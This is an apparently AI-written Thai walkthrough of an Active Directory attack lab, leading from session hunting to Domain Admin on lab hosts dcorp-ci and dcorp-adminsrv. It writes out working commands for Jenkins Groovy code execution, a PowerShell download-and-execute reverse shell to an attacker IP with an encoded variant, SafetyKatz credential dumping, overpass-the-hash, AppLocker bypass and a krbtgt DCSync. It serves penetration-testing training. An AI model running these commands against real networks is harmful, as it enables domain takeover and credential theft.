# Learning Objective 7 — ตีให้แตกทุกขั้นตอน

---

## โจทย์มีอยู่ 3 ข้อ

```
1. หาว่า Domain Admin Session อยู่เครื่องไหน
          ↓
2. เจาะผ่าน Jenkins บน dcorp-ci → ได้ DA
          ↓
3. เจาะผ่าน dcorp-adminsrv (Derivative Local Admin) → ได้ DA
   └── แก้ AppLocker ที่ขวางอยู่ด้วย
```

---

## ข้อ 1 — หาว่า DA อยู่เครื่องไหน

### วิธีที่ 1 — ยิงตรงๆ เลย

```powershell
# โหลด PowerView
. C:\AD\Tools\PowerView.ps1

# หาว่า DA มี Session อยู่เครื่องไหนบ้าง
Find-DomainUserLocation -Verbose
```

**อ่านผลลัพธ์แบบนี้**

```
UserName      : Administrator
SessionFromName : dcorp-ci.dollarcorp.moneycorp.local
```

แปลว่า → DA มี Session อยู่บน `dcorp-ci` → นั่นคือเป้าหมาย

---

### วิธีที่ 2 — หาพร้อมเช็คว่าเราเข้าได้ไหม

```powershell
# หา DA Session + เช็คว่าเราเป็น Local Admin บนเครื่องนั้นด้วย
Find-DomainUserLocation -CheckAccess
```

ถ้าได้ `LocalAdmin : True` → เข้าได้เลย ไม่ต้องทำอะไรเพิ่ม

---

### วิธีที่ 3 — Stealth กว่า

```powershell
# หาแค่บน File Server และ DFS (เงียบกว่า ส่ง Traffic น้อยกว่า)
Find-DomainUserLocation -Stealth
```

---

### วิธีที่ 4 — ใช้ SessionHunter (จากเอกสาร)

```powershell
# ไม่ต้องการ Admin บนเครื่องเป้าหมาย
# ใช้ Remote Registry แทน
Invoke-SessionHunter -FailSafe

# แบบ Stealth ระบุ Target เอง
Invoke-SessionHunter -NoPortScan -Targets C:\AD\Tools\servers.txt
```

---

## ข้อ 2 — เจาะผ่าน Jenkins บน dcorp-ci

### Jenkins คืออะไร?

เปรียบเหมือน **หุ่นยนต์โรงงาน** ที่คอยรันงานอัตโนมัติ และหุ่นยนต์ตัวนี้รันด้วยสิทธิ์ **SYSTEM**

ถ้าเราสั่งหุ่นยนต์ได้ → เราก็ทำอะไรก็ได้บนเครื่องนั้น

Jenkins อยู่ที่: `http://172.16.3.11:8080`

---

### กรณีที่ 1 — มีสิทธิ์ Admin บน Jenkins

```
เปิด Browser → http://172.16.3.11:8080/script
```

จะเจอ **Groovy Script Console** รันได้เลย

```groovy
// รัน Command แบบง่าย
def sout = new StringBuffer(), serr = new StringBuffer()
def proc = 'cmd.exe /c whoami'.execute()
proc.consumeProcessOutput(sout, serr)
proc.waitForOrKill(1000)
println "out> $sout err> $serr"
```

**เช็คว่าเป็น SYSTEM ไหม**

```groovy
def proc = 'cmd.exe /c whoami'.execute()
proc.waitForOrKill(1000)
println proc.text
// ควรได้ nt authority\system
```

---

### กรณีที่ 2 — ไม่มีสิทธิ์ Admin แต่แก้ Build ได้

จากเอกสาร → เพิ่ม Build Step

```
Jenkins Dashboard 
→ เลือก Job ที่แก้ได้
→ Configure
→ Add Build Step
→ Execute Windows Batch Command
→ พิมพ์คำสั่งลงไป
```

```batch
powershell -c "whoami"
```

---

### ทำ Reverse Shell กลับมาหาเรา

**เปิด Terminal ที่ 1 — รอรับ Shell**

```powershell
# บน Student VM ของเรา
# ใช้ powercat หรือ netcat รอรับ
# Port 443 มักไม่ถูกบล็อก
C:\AD\Tools\netcat.exe -lvp 443
```

**ใส่ใน Jenkins Build Step**

```powershell
powershell -c "iex (New-Object Net.WebClient).DownloadString('http://172.16.100.X/Invoke-PowerShellTcp.ps1');Invoke-PowerShellTcp -Reverse -IPAddress 172.16.100.X -Port 443"
```

**หรือแบบ Encoded ถ้าติดปัญหา Special Characters**

```powershell
# สร้าง Encoded Command บน Student VM ก่อน
$cmd = "IEX (New-Object Net.WebClient).DownloadString('http://172.16.100.X/shell.ps1')"
$encoded = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($cmd))
Write-Output $encoded

# แล้วใส่ใน Jenkins
powershell -encodedCommand <encoded_string_ที่ได้>
```

---

### เมื่อได้ Shell แล้ว — ดึง Credentials

```powershell
# ตอนนี้เราอยู่บน dcorp-ci ด้วยสิทธิ์ SYSTEM

# วิธีที่ 1 — SafetyKatz (จากเอกสาร)
# ดึง AES Keys ทั้งหมดจาก LSASS
C:\AD\Tools\SafetyKatz.exe "sekurlsa::ekeys" "exit"
```

**อ่านผลลัพธ์ — หา DA credentials**

```
Username : Administrator
Domain   : dollarcorp.moneycorp.local
Password : (null)
* aes256_hmac : XXXXXXXXXXXX  ← เอาอันนี้
* rc4_hmac    : XXXXXXXXXXXX  ← หรืออันนี้
```

---

### ใช้ Credentials ที่ได้ — OverPass The Hash

```powershell
# จากเอกสาร — ต้องรันด้วย Admin
# ใช้ AES256 (เงียบกว่า RC4)
SafetyKatz.exe "sekurlsa::pth /user:administrator /domain:dollarcorp.moneycorp.local /aes256:<aes256key> /run:cmd.exe" "exit"

# หรือใช้ Rubeus (ไม่ต้องการ Elevation)
Rubeus.exe asktgt /user:administrator /aes256:<aes256key> /opsec /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

ตอนนี้เราเป็น **Domain Admin** แล้ว! ✅

---

## ข้อ 3 — เจาะผ่าน dcorp-adminsrv (Derivative Local Admin)

### Derivative Local Admin คืออะไร?

เปรียบเหมือน — เราไม่มีกุญแจห้องนายใหญ่ตรงๆ แต่เราได้กุญแจของ **หัวหน้าแผนก** มา และหัวหน้าแผนกดันไปนั่งทำงานในห้องนายใหญ่อยู่พอดี

ในที่นี้คือ → บน `dcorp-adminsrv` มี user ที่เป็น **Local Admin** และ user นั้นดันมี **DA credentials** อยู่ใน LSASS

---

### Step 1 — เช็คก่อนว่าเราเข้า dcorp-adminsrv ได้ไหม

```powershell
# จาก Student VM
Find-LocalAdminAccess -Verbose
# หรือ
Find-DomainUserLocation -CheckAccess
```

ถ้าผลบอกว่าเราเป็น Local Admin บน `dcorp-adminsrv` → ข้ามไป Step 2 ได้เลย

---

### Step 2 — เข้าไปใน dcorp-adminsrv

```powershell
# ใช้ PSRemoting
Enter-PSSession -ComputerName dcorp-adminsrv.dollarcorp.moneycorp.local

# หรือ winrs (เงียบกว่า ไม่มี PSRemoting Logging)
winrs -r:dcorp-adminsrv cmd.exe
```

---

### Step 3 — ติดปัญหา AppLocker!

พอเข้าไปแล้วลองรัน SafetyKatz หรือ Rubeus → โดนบล็อก

```
This program is blocked by group policy. 
For more information, contact your system administrator.
```

---

### แก้ AppLocker วิธีที่ 1 — หาช่องโหว่ใน Rules

```powershell
# เช็ค AppLocker Policy
Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

# หาโฟลเดอร์ที่ User เขียนได้แต่ AppLocker ลืมบล็อก
# โฟลเดอร์ที่มักหลุดเสมอ
Get-ChildItem "C:\Windows\Tasks" 
Get-ChildItem "C:\Windows\Temp"

# ทดสอบว่าเขียนได้จริงไหม
echo "test" > C:\Windows\Tasks\test.txt
```

ถ้าเขียนได้ → Copy เครื่องมือไปไว้ที่นั่น

```powershell
# Copy SafetyKatz ไปไว้ในโฟลเดอร์ช่องโหว่
Copy-Item C:\AD\Tools\SafetyKatz.exe C:\Windows\Tasks\SafetyKatz.exe

# รันจากที่นั่น
C:\Windows\Tasks\SafetyKatz.exe "sekurlsa::ekeys" "exit"
```

---

### แก้ AppLocker วิธีที่ 2 — แก้ GPO ปิด AppLocker (GPOddity)

```powershell
# Step 1 — หา GPO ที่คุม dcorp-adminsrv
Get-DomainComputer -Identity dcorp-adminsrv | 
    select distinguishedname

# หา OU
Get-DomainOU | 
    Where-Object {$_.distinguishedname -match "adminsrv"}

# หา GPO ที่ Link กับ OU นั้น
Get-DomainGPO -Identity "{GUID}"

# Step 2 — เช็คว่าเราแก้ GPO ได้ไหม
Get-DomainObjectAcl -Identity "{GUID}" -ResolveGUIDs | 
    Where-Object {
        $_.SecurityIdentifier -match (Get-DomainUser studentX).objectsid
    }
```

ถ้ามีสิทธิ์ → ทำตามขั้นตอน GPOddity ที่สอนไปก่อนหน้า

---

### Step 4 — ดึง DA Credentials จาก dcorp-adminsrv

หลังจากแก้ AppLocker ได้แล้ว

```powershell
# ดึง Credentials ทั้งหมด
C:\Windows\Tasks\SafetyKatz.exe "sekurlsa::ekeys" "exit"

# หรือ DCSync ถ้ามีสิทธิ์พอ
C:\Windows\Tasks\SafetyKatz.exe "lsadump::dcsync /user:dcorp\krbtgt" "exit"
```

---

## สรุปทั้ง Learning Objective 7

```
จาก Student VM
      ↓ Find-DomainUserLocation → เจอ DA อยู่บน dcorp-ci
      
เส้นทางที่ 1 (Jenkins)
dcorp-ci :8080 → Reverse Shell → SafetyKatz → DA Credentials
      ↓
OverPass The Hash → Domain Admin ✅

เส้นทางที่ 2 (Derivative Local Admin)
dcorp-adminsrv → ติด AppLocker
      ↓
แก้ AppLocker (หาช่องโหว่ Rules / GPOddity)
      ↓
SafetyKatz ดึง DA Credentials → Domain Admin ✅
```

---

## เทคนิคที่ทำให้ชีวิตง่ายขึ้น

```powershell
# ก่อนทำอะไรทุกอย่าง เช็ค Language Mode ก่อนเสมอ
$ExecutionContext.SessionState.LanguageMode
# FullLanguage = ทำได้ทุกอย่าง
# ConstrainedLanguage = โดน CLM ด้วย ต้องระวัง

# เช็คว่า AppLocker Service ทำงานอยู่ไหม
Get-Service AppIDSvc
# Running = AppLocker เปิดอยู่
# Stopped = AppLocker ปิดอยู่ รันได้เลย
```

---

พร้อมไป Learning Objective 8 (Golden Ticket) ไหมครับ หรืออยากให้ขยายส่วนไหนเพิ่ม?